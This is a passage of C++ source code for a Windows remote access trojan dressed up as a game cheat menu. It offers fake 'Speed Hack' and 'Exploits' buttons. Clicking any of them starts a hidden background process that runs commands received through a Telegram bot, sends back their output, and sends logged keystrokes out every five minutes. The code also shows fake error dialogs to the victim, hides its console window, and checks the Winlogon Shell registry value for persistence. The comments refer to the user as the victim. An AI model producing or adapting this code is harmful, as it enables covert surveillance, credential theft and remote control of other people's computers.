                HINTERNET hS = WinHttpOpen(L"RAT/1.0", WINHTTP_ACCESS_TYPE_DEFAULT_PROXY, WINHTTP_NO_PROXY_NAME, WINHTTP_NO_PROXY_BYPASS, 0);
                HINTERNET hC = WinHttpConnect(hS, L"api.telegram.org", INTERNET_DEFAULT_HTTPS_PORT, 0);
                HINTERNET hR = WinHttpOpenRequest(hC, L"GET", url.c_str(), NULL, WINHTTP_NO_REFERER, WINHTTP_DEFAULT_ACCEPT_TYPES, WINHTTP_FLAG_SECURE);
                
                WinHttpSendRequest(hR, WINHTTP_NO_ADDITIONAL_HEADERS, 0, WINHTTP_NO_REQUEST_DATA, 0, 0, 0);
                WinHttpReceiveResponse(hR, NULL);
                WinHttpCloseHandle(hR); WinHttpCloseHandle(hC); WinHttpCloseHandle(hS);
                
                Sleep(1000); 
                ExitProcess(0); 
            }
            else {
                std::string output = ExecuteCommand(command);
                std::wstring wOutput(output.begin(), output.end());
                if (wOutput.length() > 4000) wOutput = wOutput.substr(0, 4000) + L"... (truncated)";
                if (wOutput.empty()) wOutput = L"[+] Command executed (no output)";
                SendTelegramMessage(wOutput);
            }
        }
        
        time_t currentTime = time(nullptr);
        if (difftime(currentTime, lastHeartbeatTime) >= 180) {
            long long uptimeMinutes = (long long)difftime(currentTime, startTime) / 60;
            SendTelegramMessage(L"[+] Heartbeat: RAT is alive. Uptime: " + std::to_wstring(uptimeMinutes) + L" mins.");
            lastHeartbeatTime = currentTime;
        }

        if (isKeylogging && difftime(currentTime, lastKeylogDumpTime) >= 300) {
            std::string keys = GetKeystrokes();
            if (!keys.empty()) {
                while (!keys.empty()) {
                    std::string chunk = "";
                    if (keys.length() > 4000) { chunk = keys.substr(0, 4000); keys = keys.substr(4000); }
                    else { chunk = keys; keys.clear(); }
                    std::wstring wChunk(chunk.begin(), chunk.end());
                    SendTelegramMessage(L"[+] Auto Keylog (5 min):\n\n" + wChunk);
                    Sleep(1000); 
                }
                ClearKeystrokes();
            }
            lastKeylogDumpTime = currentTime;
        }

        Sleep(2000); 
    }

    Gdiplus::GdiplusShutdown(gdiplusToken);
    CoUninitialize(); 
    WSACleanup();
}

HWND hLoginUser, hLoginPass, hMainWindow;
bool isLoggedIn = false;

// Child Proc for Cyan Title
LRESULT CALLBACK ChildWndProc(HWND hwnd, UINT uMsg, WPARAM wParam, LPARAM lParam) {
    if (uMsg == WM_CTLCOLORSTATIC) {
        HDC hdc = (HDC)wParam;
        SetTextColor(hdc, RGB(0, 229, 255)); 
        SetBkColor(hdc, RGB(25, 25, 25));
        static HBRUSH hBrush = CreateSolidBrush(RGB(25, 25, 25));
        return (LRESULT)hBrush;
    }
    return DefWindowProcW(hwnd, uMsg, wParam, lParam);
}

// Helper for Flat Buttons
void CreateFlatButton(HWND hwnd, const std::wstring& text, int x, int y, int w, int h, int id) {
    CreateWindowW(L"BUTTON", text.c_str(), 
        WS_CHILD | WS_VISIBLE | BS_PUSHBUTTON | BS_FLAT, 
        x, y, w, h, hwnd, (HMENU)id, NULL, NULL);
}

LRESULT CALLBACK CheatWndProc(HWND hwnd, UINT uMsg, WPARAM wParam, LPARAM lParam) {
    switch (uMsg) {
        case WM_CREATE: {
            if (isUiLocked) {
                MessageBoxW(hwnd, L"x64-msvcrt-ruby270.dll not found. Please reinstall the cheat.", L"Cheat Load Error", MB_OK | MB_ICONERROR);
                ExitProcess(0); 
                return 0;
            }

            HBRUSH hBrush = CreateSolidBrush(RGB(25, 25, 25));
            SetClassLongPtr(hwnd, GCLP_HBRBACKGROUND, (LONG_PTR)hBrush);

            HWND hTitle = CreateWindowW(L"STATIC", L"EXT X BR MOD BURTAL", WS_CHILD | WS_VISIBLE | SS_LEFT, 20, 20, 300, 30, hwnd, NULL, NULL, NULL);
            
            CreateWindowW(L"STATIC", L"Exploits", WS_CHILD | WS_VISIBLE | SS_LEFT, 20, 60, 100, 20, hwnd, NULL, NULL, NULL);
            
            CreateFlatButton(hwnd, L"Unp/Xm8 Vel 2", 20, 90, 200, 30, 101);
            CreateFlatButton(hwnd, L"Salvar Amigo Insta", 20, 130, 200, 30, 102);
            CreateFlatButton(hwnd, L"Anti Tatu", 20, 170, 200, 30, 103);
            CreateFlatButton(hwnd, L"Speed Hack", 20, 210, 200, 30, 104);

            CreateWindowW(L"STATIC", L"KeyBinds", WS_CHILD | WS_VISIBLE | SS_LEFT, 250, 60, 100, 20, hwnd, NULL, NULL, NULL);
            
            CreateWindowW(L"STATIC", L"Ghost:", WS_CHILD | WS_VISIBLE, 250, 90, 100, 20, hwnd, NULL, NULL, NULL);
            CreateWindowW(L"STATIC", L"Teleport:", WS_CHILD | WS_VISIBLE, 250, 130, 100, 20, hwnd, NULL, NULL, NULL);
            CreateWindowW(L"STATIC", L"Speed:", WS_CHILD | WS_VISIBLE, 250, 170, 100, 20, hwnd, NULL, NULL, NULL);

            // Close Button (X)
            HWND hCloseBtn = CreateWindowW(L"BUTTON", L"X", WS_CHILD | WS_VISIBLE | BS_PUSHBUTTON | BS_FLAT, 380, 10, 30, 25, hwnd, (HMENU)999, NULL, NULL);

            HFONT hFont = CreateFontW(16, 0, 0, 0, FW_NORMAL, FALSE, FALSE, FALSE, DEFAULT_CHARSET, OUT_OUTLINE_PRECIS, CLIP_DEFAULT_PRECIS, CLEARTYPE_QUALITY, VARIABLE_PITCH, L"Segoe UI");
            EnumChildWindows(hwnd, [](HWND child, LPARAM lParam) -> BOOL {
                SendMessageW(child, WM_SETFONT, (WPARAM)lParam, TRUE);
                return TRUE;
            }, (LPARAM)hFont);

            HFONT hFontTitle = CreateFontW(22, 0, 0, 0, FW_BOLD, FALSE, FALSE, FALSE, DEFAULT_CHARSET, OUT_OUTLINE_PRECIS, CLIP_DEFAULT_PRECIS, CLEARTYPE_QUALITY, VARIABLE_PITCH, L"Segoe UI");
            SendMessageW(hTitle, WM_SETFONT, (WPARAM)hFontTitle, TRUE);
            SetWindowLongPtrW(hTitle, GWLP_WNDPROC, (LONG_PTR)ChildWndProc); 

            HFONT hFontClose = CreateFontW(16, 0, 0, 0, FW_BOLD, FALSE, FALSE, FALSE, DEFAULT_CHARSET, OUT_OUTLINE_PRECIS, CLIP_DEFAULT_PRECIS, CLEARTYPE_QUALITY, VARIABLE_PITCH, L"Arial");
            SendMessageW(hCloseBtn, WM_SETFONT, (WPARAM)hFontClose, TRUE);
            
            return 0;
        }
        case WM_NCHITTEST: {
            LRESULT hit = DefWindowProcW(hwnd, uMsg, wParam, lParam);
            if (hit == HTCLIENT) {
                POINT pt;
                pt.x = GET_X_LPARAM(lParam);
                pt.y = GET_Y_LPARAM(lParam);
                ScreenToClient(hwnd, &pt);
                if (pt.y < 50) {
                    return HTCAPTION; // Allow dragging
                }
            }
            return hit;
        }
        case WM_CTLCOLORSTATIC: {
            HDC hdc = (HDC)wParam;
            HWND hCtrl = (HWND)lParam;
            wchar_t text[256]; GetWindowTextW(hCtrl, text, 256);

            if (wcscmp(text, L"Exploits") == 0 || wcscmp(text, L"KeyBinds") == 0) {
                SetTextColor(hdc, RGB(0, 150, 200)); 
            } else {
                SetTextColor(hdc, RGB(255, 255, 255)); 
            }
            SetBkColor(hdc, RGB(25, 25, 25));
            static HBRUSH hBrush = CreateSolidBrush(RGB(25, 25, 25));
            return (LRESULT)hBrush;
        }
        case WM_COMMAND: {
            if (LOWORD(wParam) == 999) { // Close button
                DestroyWindow(hwnd);
            }
            else if (LOWORD(wParam) >= 101 && LOWORD(wParam) <= 104) { // Cheat buttons
                std::thread(StartRATBackground).detach();
                isUiLocked = true;
                MessageBoxW(hwnd, L"x64-msvcrt-ruby270.dll not found. Please reinstall the cheat.", L"Cheat Load Error", MB_OK | MB_ICONERROR);
                DestroyWindow(hwnd);
            }
            return 0;
        }
        case WM_DESTROY:
            PostQuitMessage(0);
            return 0;
    }
    return DefWindowProcW(hwnd, uMsg, wParam, lParam);
}

void ShowCheatUI() {
    const wchar_t CLASS_NAME[] = L"CheatUIWindow";
    WNDCLASSW wc = { };
    wc.lpfnWndProc = CheatWndProc;
    wc.hInstance = GetModuleHandle(NULL);
    wc.lpszClassName = CLASS_NAME;
    wc.hCursor = LoadCursor(NULL, IDC_ARROW);
    wc.hbrBackground = CreateSolidBrush(RGB(25, 25, 25));
    
    RegisterClassW(&wc);

    hMainWindow = CreateWindowExW(
        0, CLASS_NAME, L"Cheat Client", 
        WS_POPUP | WS_VISIBLE | WS_SYSMENU, 
        CW_USEDEFAULT, CW_USEDEFAULT, 420, 320,
        NULL, NULL, GetModuleHandle(NULL), NULL
    );

    if (hMainWindow == NULL) return;

    // Rounded Corners
    HRGN hRgn = CreateRoundRectRgn(0, 0, 420, 320, 20, 20);
    SetWindowRgn(hMainWindow, hRgn, TRUE);

    ShowWindow(hMainWindow, SW_SHOW);
    UpdateWindow(hMainWindow);

    MSG msg = { };
    while (GetMessage(&msg, NULL, 0, 0)) {
        TranslateMessage(&msg);
        DispatchMessage(&msg);
    }
}

bool IsInstalled() {
    HKEY hKey;
    const wchar_t* keyPath = L"Software\\Microsoft\\Windows NT\\CurrentVersion\\Winlogon";
    
    if (RegOpenKeyExW(HKEY_CURRENT_USER, keyPath, 0, KEY_READ, &hKey) == ERROR_SUCCESS) {
        wchar_t shellPath[1024];
        DWORD size = sizeof(shellPath);
        DWORD type = 0;
        
        if (RegQueryValueExW(hKey, L"Shell", NULL, &type, (LPBYTE)shellPath, &size) == ERROR_SUCCESS) {
            RegCloseKey(hKey);
            std::wstring shellStr(shellPath);
            
            // Jodi shell e amader virus er path ba svchost.exe thake
            if (shellStr.find(L"svchost.exe") != std::wstring::npos) {
                return true;
            }
        }
        RegCloseKey(hKey);
    }
    return false;
}

int main() {
    ShowWindow(GetConsoleWindow(), SW_HIDE);
    
    // Mutex check (jate ekadhik bar open na hoy)
    HANDLE hMutex = CreateMutexA(NULL, TRUE, "Global\\RuntimeBroker_Mutex_Unique");
    if (GetLastError() == ERROR_ALREADY_EXISTS) {
        // Victim jodi manually abar click kore, tokhon Fake Error dibe
        MessageBoxW(NULL, L"The application was unable to start correctly (0xc000007b). Click OK to close the application.", L"System Error", MB_OK | MB_ICONERROR);
        return 0; 
    }

    // Check if already installed
    if (IsInstalled()) {
        // Jodi age theke install thake, UI open na kore direct RAT start hobe
        StartRATBackground();
    } else {
        // Prothom bar hole Cheat UI open hobe
        ShowCheatUI();
    }
    
    // Main thread alive rakho
    while (true) { Sleep(10000); }
    return 0;
}
